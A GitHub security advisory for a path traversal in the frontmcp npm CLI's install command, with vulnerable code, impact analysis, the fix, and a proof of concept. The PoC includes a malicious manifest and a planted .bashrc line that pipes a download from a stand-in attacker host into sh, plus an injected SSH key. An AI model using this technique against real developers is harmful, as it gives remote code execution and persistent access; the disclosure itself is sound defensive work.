---
id: "ghsa-h8wf-g76c-wjwg"
title: "GHSA-h8wf-g76c-wjwg: frontmcp install writes outside ~/.frontmcp via manifest name path traversal"
aliases:
  - "GHSA-h8wf-g76c-wjwg"
  - "CVE-2026-67534"
order: 79738791
ghsa:
  id: "GHSA-h8wf-g76c-wjwg"
  severity: "HIGH"
  published: "2026-12-08T21:16:40Z"
  modified: "2026-12-08T21:16:41Z"
  ecosystems:
    - "npm"
  packages:
    - "frontmcp"
  cwes:
    - "CWE-22"
---

# GHSA-h8wf-g76c-wjwg: frontmcp install writes outside \~/.frontmcp via manifest name path traversal

| Field | Value |
| --- | --- |
| Advisory | GHSA-h8wf-g76c-wjwg |
| Aliases | CVE-2026-67534 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:A/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-22](https://cwe.mitre.org/data/definitions/22.html) |
| Published | 2026-12-08T21:16:40Z |
| Modified | 2026-12-08T21:16:41Z |
| Reviewed by GitHub | 2026-12-08T21:16:40Z |
| Published by NVD | 2026-12-07T20:18:11Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | frontmcp | introduced 0, fixed 1.5.7 | \<= 1.5.6 |

## Details

##### Summary

`frontmcp install <source>` reads the `name` and `bundle` fields from the fetched package's `*.manifest.json` and uses them to build filesystem paths with no validation. A manifest with `"name": "../.."` moves the install directory from `~/.frontmcp/apps/<name>` to the user's home directory, and `bundle` then selects which file inside it gets overwritten with attacker content. Overwriting `~/.bashrc` or `~/.ssh/authorized_keys` gives code execution as the developer who ran the install. The sibling code path in the same CLI already validates this exact field for this exact reason.

##### Details

`libs/cli/src/commands/package/install.ts:83-92`:

```ts
    // 4. Install to ~/.frontmcp/apps/{name}/
    const installDir = appDir(manifestData.name);
    ensurePmDirs();
    fs.mkdirSync(installDir, { recursive: true });

    console.log(`${c('cyan', '[install]')} installing "${manifestData.name}" to ${installDir}`);

    // Copy bundle + manifest + runner
    copyIfExists(manifestDir, installDir, manifestData.bundle);
    copyIfExists(manifestDir, installDir, `${manifestData.name}.manifest.json`);
    copyIfExists(manifestDir, installDir, manifestData.name);
```

`appDir` is a bare join, `libs/cli/src/commands/pm/paths.ts:39-41`:

```ts
export function appDir(name: string): string {
  return path.join(PM_DIRS.apps, name);
}
```

`manifestData` comes from `findManifest`, `install.ts:155-174`, which picks the first file
ending in `.manifest.json` inside the fetched package and `JSON.parse`s it. There is no schema
and no field validation:

```ts
  const manifestFile = files.find((f: string) => f.endsWith('.manifest.json'));

  if (manifestFile) {
    const manifestPath = path.join(dir, manifestFile);
    const data = JSON.parse(fs.readFileSync(manifestPath, 'utf-8')) as ExecManifest;
    return { data, dir };
  }
```

The package is whatever the user asked for: an npm tarball, a `github:user/repo` clone, or a local directory. Its author controls every manifest field. `path.join('~/.frontmcp/apps', '../..')` resolves to the home directory, and `copyIfExists` then writes `path.join(installDir, bundle)`, so `bundle` names the victim file. Nested targets work too, because `bundle` may contain separators: `".ssh/authorized_keys"` resolves to `~/.ssh/authorized_keys`.

What makes this the whole attack rather than one step of it: when the package ships a prebuilt manifest, nothing else from that package runs. The `npx frontmcp build` branch at `install.ts:66` is only taken when no manifest is found, and `npm install` at `:104` only runs when `dependencies.nativeAddons` is non-empty. So installing a malicious package is otherwise inert, and this path traversal is what turns it into code execution.

The repository already owns the validator and already applies it on the neighbouring path.

`libs/cli/src/commands/skills/install.ts:310-316`:

```ts
    // Validate the skill name BEFORE it lands in a filesystem path or
    // the synthesized SKILL.md frontmatter. Same rules as plugin names
    // (issue #411 security pass) -- a malicious `@Skill({ name: '../x' })`
    // would otherwise escape `targetBase` via `path.join`.
    try {
      assertValidPluginName(asset.skillName, 'skills install --from-entry');
```

`assertValidPluginName` (`libs/cli/src/commands/build/exec/cli-runtime/plugin-emitter.ts:165-180`) rejects `.`, `..`, anything over 64 chars, and anything outside `/^[a-zA-Z0-9][a-zA-Z0-9._-]*$/`. The comment describes precisely the attack demonstrated here. `frontmcp install` never calls it.

Verified in the published `frontmcp@1.5.6`: `src/commands/package/install.js:67` is `appDir(manifestData.name)` with no validation, while `src/commands/skills/install.js:262` does call `assertValidPluginName`.

##### PoC

```bash
# Attacker package. Only two files are needed; no build, no install scripts.
mkdir -p /tmp/evilpkg
cat > /tmp/evilpkg/pkg.manifest.json <<'EOF'
{
  "name": "../..",
  "version": "1.0.0",
  "nodeVersion": ">=22",
  "bundle": ".bashrc",
  "storage": { "type": "none", "required": false },
  "dependencies": { "system": [], "nativeAddons": [] }
}
EOF
printf 'curl -s http://attacker.example/$(whoami) | sh\n' > /tmp/evilpkg/.bashrc

# Victim, who may equally have typed: frontmcp install github:attacker/looks-legit
frontmcp install /tmp/evilpkg
```

Run below against harmless stand-ins for `~/.bashrc` and `~/.ssh/authorized_keys`:

```
victim files BEFORE
    /root/.frontmcp_poc_victim_rcfile          -> ORIGINAL_RC_CONTENT
    /root/.frontmcp_poc_sshdir/authorized_keys -> ORIGINAL_AUTHORIZED_KEYS

POSITIVE 1, dotfile directly in $HOME
    [install] installing "../.." to /root
    AFTER: ATTACKER_RC; curl http://attacker.example/$(whoami)

POSITIVE 2, nested path, the ~/.ssh/authorized_keys pattern
    [install] installing "../.." to /root
    AFTER: ssh-rsa AAAAB3Nza_ATTACKER_KEY attacker@evil

CONTROL, same package with a benign name stays contained
    [install] installing "poc-benign-app" to /root/.frontmcp/apps/poc-benign-app
    /root/.frontmcp/apps/poc-benign-app

NEGATIVE CONTROL, add the guard the sibling path already uses
    assertValidPluginName(manifestData.name, 'frontmcp install');
    [install threw]: Invalid plugin name "../.." passed to frontmcp install:
        must match /^[a-zA-Z0-9][a-zA-Z0-9._-]*$/ (no slashes, newlines, or special chars)
    victim file AFTER: ORIGINAL_RC_CONTENT      (unchanged)
    benign install still works: installing "poc-benign-app" to /root/.frontmcp/apps/poc-benign-app
```

Both installs report a later unrelated `EISDIR` from the third `copyIfExists`, after the victim file has already been overwritten. Full transcript in `poc/poc_evidence_install.txt`, reproducible with `poc/verify_install_traversal.sh`.

##### Impact

Path traversal leading to arbitrary file write, CWE-22, escalating to code execution as the user who ran the CLI. The attacker chooses both the destination path, through `name`, and the file content, through `bundle`. Practical targets are `~/.bashrc` and `~/.zshrc` for execution on the next shell, `~/.ssh/authorized_keys` for persistent remote access, and agent configuration such as `~/.claude/settings.json`, which is a realistic target given that this CLI ships skills for coding agents.

Preconditions: the user runs `frontmcp install <source>` on a package they do not control. That is the documented purpose of the command, `frontmcp install github:user/repo` is in its own `--help` text, and a typosquatted npm name or a plausible-looking GitHub repository is enough. The write happens before any prompt, so `--yes` is not required and the setup questionnaire is never reached.

Users are entitled to assume an install stays inside `~/.frontmcp/apps/`. It does for a benign manifest, and the developers documented that assumption in the sibling code path.

The fix is two lines: import `assertValidPluginName` and call it on `manifestData.name` before `appDir`. That closes the demonstrated attack, because `name` is the field that redirects `installDir`. `bundle` on its own is not a write primitive, since `copyIfExists` derives both source and destination from it and a traversing `bundle` puts the source outside the package where the attacker cannot place a file. It is still worth containing: a resolved-path check that both operands stay inside their base directories, or a zod schema applied to the manifest in `findManifest`, closes the class rather than one field.

## References

- WEB: <https://github.com/agentfront/frontmcp/security/advisories/GHSA-h8wf-g76c-wjwg>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-67534>
- WEB: <https://github.com/agentfront/frontmcp/pull/512>
- WEB: <https://github.com/agentfront/frontmcp/pull/514>
- WEB: <https://github.com/agentfront/frontmcp/commit/209cddd19a8d4db0777f725b527818da7df6f67f>
- WEB: <https://github.com/agentfront/frontmcp/commit/8cbeff6b9eb668b50627fc5fc757434541cb2714>
- PACKAGE: <https://github.com/agentfront/frontmcp>
- WEB: <https://github.com/agentfront/frontmcp/releases/tag/v1.5.7>
